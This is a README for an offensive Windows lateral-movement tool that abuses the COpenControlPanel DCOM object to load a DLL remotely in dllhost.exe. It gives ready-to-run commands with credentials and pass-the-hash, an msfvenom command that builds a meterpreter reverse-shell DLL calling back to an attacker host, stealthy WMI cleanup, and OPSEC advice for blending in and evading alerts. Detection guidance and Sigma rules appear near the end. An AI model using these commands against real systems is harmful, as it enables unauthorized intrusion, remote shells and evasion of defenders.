# CPL DCOM Trigger

Lateral movement tool using COpenControlPanel DCOM object to load DLLs remotely.

## Overview

This technique abuses the `COpenControlPanel` DCOM object to trigger loading of DLLs registered as Control Panel items. The DLL executes in `dllhost.exe` (COM Surrogate) without spawning `cmd.exe` or `powershell.exe`.

**Based on research by Kaspersky (Haidar Kabibo):**
- https://securelist.com/lateral-movement-via-dcom-abusing-control-panel/118232/
- https://github.com/klsecservices/CPLDCOMTrigger

## Technical Details

| Component | Value |
|-----------|-------|
| CLSID | `{06622D85-6856-4460-8DE1-A81921B41C4B}` (COpenControlPanel) |
| IID | `{D11AD862-66DE-4DF4-BF6C-1F5621996AF1}` (IOpenControlPanel) |
| Method | `Open(LPCWSTR pszName, LPCWSTR pszPage, IUnknown* punkSite)` |
| Registry | `HKCU\Software\Microsoft\Windows\CurrentVersion\Control Panel\Cpls` |
| Registry (Alt) | `HKLM\Software\Microsoft\Windows\CurrentVersion\Control Panel\Cpls` |
| Process | DLL loads in `dllhost.exe` (COM Surrogate) |

## How It Works

```
┌─────────────┐     SMB (445)      ┌─────────────┐
│   Attacker  │ ──────────────────►│   Target    │
│             │     Upload DLL     │             │
└─────────────┘                    └─────────────┘
       │                                  │
       │         Remote Registry          │
       │ ────────────────────────────────►│ Register in
       │         (port 445)               │ Control Panel\Cpls
       │                                  │
       │            DCOM                  │
       │ ────────────────────────────────►│ IOpenControlPanel::Open()
       │      (port 135 + dynamic)        │
       │                                  ▼
       │                           ┌─────────────┐
       │                           │ dllhost.exe │
       │                           │ loads DLL   │
       │                           └─────────────┘
```

### Execution Flow

1. **Upload DLL** to target via SMB (C$ share) - default: `C:\Windows\System32`
2. **Register DLL** path in Control Panel registry (HKCU or HKLM)
3. **Trigger via DCOM** - `IOpenControlPanel::Open()` enumerates all registered CPLs
4. **DLL executes** in `dllhost.exe` context
5. **(Optional) Cleanup** - Terminate dllhost, remove registry, delete DLL

### Key Findings

- **First trigger initializes** COpenControlPanel (may not load DLL immediately)
- **Subsequent triggers** reliably load the DLL
- **Both HKCU and HKLM** work for remote triggering
- **No cmd.exe/powershell.exe** spawned - stealthy execution

## Requirements

- Python 3.6+
- Impacket library (`pip install impacket`)
- Administrative credentials on target
- Network access: SMB (445), RPC (135), DCOM (dynamic ports)

## Installation

```bash
pip install impacket
```

## Usage

### Command Line Format

```
python3 cpl_dcom_trigger.py -i <target> -u <user> -p <password> [options]
```

### Required Arguments

| Argument | Description |
|----------|-------------|
| `-i, --target` | Target IP address |
| `-u, --username` | Username |
| `-p, --password` | Password (or use `-H` for hash) |

### Authentication Options

| Option | Description |
|--------|-------------|
| `-p, --password` | Password |
| `-H, --hashes` | NTLM hashes (`LMHASH:NTHASH` or `:NTHASH`) |
| `-d, --domain` | Domain name |

### Execution Options

| Option | Description |
|--------|-------------|
| `-f, --file` | Local DLL file to upload |
| `-n, --name` | DLL filename on target (default: random 10 chars) |
| `--upload-path` | Upload directory (default: `C:\Windows\Temp`) |
| `--reg-name` | Registry value name (default: random 8 chars) |
| `--hklm` | Use HKLM instead of HKCU (default: HKCU) |
| `--init` | Run init trigger first (for first-time setup) |
| `--trigger-only` | Only trigger (skip upload/register) |
| `--dcom-test` | Test DCOM connectivity before execution |
| `--no-cleanup` | Do NOT cleanup after execution (default: auto cleanup) |
| `--timeout` | DCOM call timeout in seconds (default: 5) |

### Default Behavior

| Setting | Default |
|---------|---------|
| DLL Name | Random 10 alphanumeric chars (e.g., `a1b2c3d4e5.dll`) |
| Upload Path | `C:\Windows\Temp` |
| Registry Name | Random 8 alphanumeric chars (e.g., `x9y8z7w6`) |
| Hive | HKCU |
| **Auto Cleanup** | **Yes** (kills dllhost, removes registry, deletes DLL) |

## Examples

### Test DCOM Connectivity (Recommended First Step)

```bash
python3 cpl_dcom_trigger.py -i 192.168.1.10 -d DOMAIN -u admin -p 'Password123' --dcom-test
```

This tests if DCOM is accessible before uploading any files. Common error codes:
- `0x800706BA`: RPC server unavailable (firewall blocking DCOM ports)
- `0x80070005`: Access denied
- `0x80080005`: Server execution failed

### Basic Execution (HKCU)

```bash
python3 cpl_dcom_trigger.py -i 192.168.1.10 -d DOMAIN -u admin -p 'Password123' -f payload.dll
```

Uploads to `C:\Windows\Temp\<random>.dll`, registers with random name in HKCU.

**Output will show the actual paths used - save these for cleanup!**

### Use HKLM

```bash
python3 cpl_dcom_trigger.py -i 192.168.1.10 -d DOMAIN -u admin -p 'Password123' -f payload.dll --hklm
```

Same as above but registers in HKLM instead of HKCU.

### Custom DLL Name and Path

```bash
python3 cpl_dcom_trigger.py -i 192.168.1.10 -d DOMAIN -u admin -p 'Password123' \
    -f payload.dll -n updatesvc.dll --upload-path 'C:\ProgramData'
```

### Pass-the-Hash

```bash
python3 cpl_dcom_trigger.py -i 192.168.1.10 -d DOMAIN -u admin \
    -H :aad3b435b51404eeaad3b435b51404ee -f payload.dll
```

### First-Time Setup (Init Trigger)

```bash
python3 cpl_dcom_trigger.py -i 192.168.1.10 -d DOMAIN -u admin -p 'Password123' \
    -f payload.dll --init
```

Use `--init` on first execution to initialize the COpenControlPanel COM object.

### Trigger Only (DLL Already Registered)

```bash
python3 cpl_dcom_trigger.py -i 192.168.1.10 -d DOMAIN -u admin -p 'Password123' --trigger-only
```

### Execute with Cleanup

```bash
python3 cpl_dcom_trigger.py -i 192.168.1.10 -d DOMAIN -u admin -p 'Password123' \
    -f payload.dll --cleanup
```

### Skip Cleanup (Keep DLL on Target)

Use `--no-cleanup` if you want to leave the DLL and registry entry on target:

```bash
python3 cpl_dcom_trigger.py -i 192.168.1.10 -d DOMAIN -u admin -p 'Password123' -f payload.dll --no-cleanup
```

## Auto Cleanup Process

After successful execution, the tool automatically:

1. **Finds** COpenControlPanel dllhost.exe processes via WMI query
2. **Terminates** them using `Win32_Process.Terminate()` method (pure WMI, no cmd.exe)
3. **Removes** registry entry from Control Panel\Cpls
4. **Deletes** DLL file via SMB

This approach is stealthier than using `taskkill` or service creation.

## Creating Payload DLLs

### Simple Test DLL (MessageBox)

```c
// test.c
#include <windows.h>

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        MessageBox(NULL, "CPL Trigger Works!", "Success", MB_OK);
    }
    return TRUE;
}
```

Compile:
```bash
x86_64-w64-mingw32-gcc -shared -o test.dll test.c
```

### Proof-of-Concept DLL (Creates File)

```c
// poc.c
#include <windows.h>
#include <stdio.h>

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        FILE *f = fopen("C:\\Windows\\Temp\\cpl_triggered.txt", "a");
        if (f) {
            SYSTEMTIME st;
            GetLocalTime(&st);
            fprintf(f, "[%04d-%02d-%02d %02d:%02d:%02d] CPL DLL Loaded! PID: %d\n",
                    st.wYear, st.wMonth, st.wDay,
                    st.wHour, st.wMinute, st.wSecond,
                    GetCurrentProcessId());
            fclose(f);
        }
    }
    return TRUE;
}
```

### Using msfvenom

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.5 LPORT=4444 -f dll -o payload.dll
```

## Detection

### Registry Monitoring

Monitor for new values in:
- `HKCU\Software\Microsoft\Windows\CurrentVersion\Control Panel\Cpls`
- `HKLM\Software\Microsoft\Windows\CurrentVersion\Control Panel\Cpls`

### Process Monitoring

- `dllhost.exe` loading unusual DLLs from non-standard paths
- `dllhost.exe` with command line containing `{06622D85-6856-4460-8DE1-A81921B41C4B}`
- `dllhost.exe` with network connections

### Network Indicators

- DCOM traffic to COpenControlPanel object (CLSID: `06622D85-6856-4460-8DE1-A81921B41C4B`)
- Remote Registry service access
- SMB file writes to System32 or other directories

### Event IDs

| Event ID | Source | Description |
|----------|--------|-------------|
| 4657 | Security | Registry value modified |
| 4688 | Security | Process creation (dllhost.exe) |
| 5145 | Security | SMB share access |
| 7045 | System | Service installed (if using service-based cleanup) |

### Sigma Rule Example

```yaml
title: CPL DCOM Trigger - Control Panel Registry Modification
status: experimental
logsource:
    product: windows
    category: registry_set
detection:
    selection:
        TargetObject|contains: '\Control Panel\Cpls'
    filter:
        Image|endswith:
            - '\msiexec.exe'
            - '\setup.exe'
    condition: selection and not filter
falsepositives:
    - Legitimate software installation
level: high
```

```yaml
title: CPL DCOM Trigger - Suspicious DllHost CommandLine
status: experimental
logsource:
    product: windows
    category: process_creation
detection:
    selection:
        Image|endswith: '\dllhost.exe'
        CommandLine|contains: '06622D85-6856-4460-8DE1-A81921B41C4B'
    condition: selection
falsepositives:
    - Legitimate Control Panel usage (rare for this specific CLSID)
level: medium
```

## OPSEC Considerations

1. **DLL Location**: Use legitimate-looking paths like `C:\Windows\System32` or `C:\ProgramData`

2. **DLL Name**: Use names that blend in (default names are designed for this)

3. **Registry Name**: Use legitimate-looking names like `PrintAssistant` or `DiagnosticsService`

4. **Cleanup**: Always cleanup after operation to reduce forensic artifacts

5. **DLL Signing**: Unsigned DLLs may trigger security alerts (consider signing)

6. **First Trigger**: Use `--init` flag to warm up the COM object before the actual payload

7. **Timing**: The DCOM call may timeout - this is expected and doesn't indicate failure

## Troubleshooting

### "Access Denied" on Registry

- Ensure you have administrative privileges
- Remote Registry service must be running on target

### "RPC Server Unavailable"

- Check network connectivity
- Verify DCOM is enabled on target
- Check firewall rules for RPC/DCOM ports (135, 445, dynamic)

### DLL Not Loading

- Verify DLL architecture matches target (x64 vs x86)
- Check DLL dependencies
- Verify registry path is correct
- Try using `--init` flag for first-time setup
- Run trigger twice (first initializes, second executes)

### DCOM Connection Timeout

- This is often expected behavior
- The DLL may still load despite timeout
- Check target for proof of execution

### Cleanup Fails - File in Use

- The dllhost.exe process holds the DLL
- Tool will attempt to terminate it via WMI
- If still fails, wait for COM timeout (~5-10 min) or manually kill

## Limitations

- Requires administrative credentials
- Requires Remote Registry service (usually enabled by default)
- DCOM uses dynamic ports (may be blocked by firewall)
- DLL must be compatible with dllhost.exe architecture (x64/x86)
- First trigger may only initialize COM object (use `--init` or trigger twice)

## References

- [Kaspersky Research: Lateral Movement via DCOM](https://securelist.com/lateral-movement-via-dcom-abusing-control-panel/118232/)
- [MITRE ATT&CK T1218.002 - Control Panel](https://attack.mitre.org/techniques/T1218/002/)
- [MITRE ATT&CK T1021.003 - DCOM](https://attack.mitre.org/techniques/T1021/003/)
- [Microsoft: Control Panel Items](https://learn.microsoft.com/en-us/windows/win32/shell/control-panel-applications)
- [Microsoft: IOpenControlPanel Interface](https://learn.microsoft.com/en-us/windows/win32/api/shobjidl_core/nn-shobjidl_core-iopencontrolpanel)

## Disclaimer

This tool is provided for authorized security testing and educational purposes only. Unauthorized access to computer systems is illegal. Always obtain proper authorization before testing.

## License

MIT License